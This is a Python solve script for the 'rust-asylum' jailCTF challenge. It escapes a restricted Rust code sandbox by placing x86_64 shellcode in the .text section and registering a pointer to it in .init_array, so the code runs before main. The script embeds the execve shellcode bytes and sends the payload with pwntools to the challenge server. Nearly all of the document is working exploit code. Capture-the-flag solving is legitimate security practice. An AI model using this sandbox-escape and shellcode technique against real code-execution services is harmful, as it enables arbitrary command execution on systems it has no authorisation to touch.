#!/usr/bin/env python3
"""
rust-asylum (jailCTF) — exploit

Constraints on user source (wrapped as `fn main(){SRC}`):
  - banned chars: (){}! and A-Z
  - banned substring: "unsafe"
  - printable ASCII only

No function calls, blocks, macros, or PascalCase types are possible.
Instead:

1. Embed x86_64 shellcode as a byte array in `.text` (executable).
2. Put a pointer to that array in `.init_array` using:
       static mut x: *const u8 = &s as *const u8;
   `static mut` skips Sync checks; `*const u8` avoids writing `fn()` (parens banned).
3. The dynamic linker invokes every `.init_array` entry before `main`, so the
   shellcode runs as if it were a constructor.

Shellcode: execve("/readflag", ["/readflag", "givemetheflag"], NULL)
"""

from pwn import *

# nasm-assembled execve("/readflag", ["/readflag", "givemetheflag"], NULL)
sc = bytes(
    [
        49, 210, 72, 184, 101, 102, 108, 97, 103, 0, 0, 0, 80, 72, 184, 103,
        105, 118, 101, 109, 101, 116, 104, 80, 72, 137, 225, 184, 103, 0, 0, 0,
        80, 72, 184, 47, 114, 101, 97, 100, 102, 108, 97, 80, 72, 137, 231, 49,
        192, 80, 81, 87, 72, 137, 230, 106, 59, 88, 15, 5, 106, 60, 88, 106, 1,
        95, 15, 5,
    ]
)
sc_lit = ",".join(str(b) for b in sc)
payload = (
    f'#[link_section=".text"]#[used]static s:[u8;{len(sc)}]=[{sc_lit}];'
    f'#[link_section=".init_array"]#[used]static mut x:*const u8=&s as *const u8;'
)


def main():
    r = remote("challs.pyjail.club", 21059)
    r.recvuntil(b"> ")
    r.sendline(payload.encode())
    print(r.recvall(timeout=60).decode())


if __name__ == "__main__":
    main()
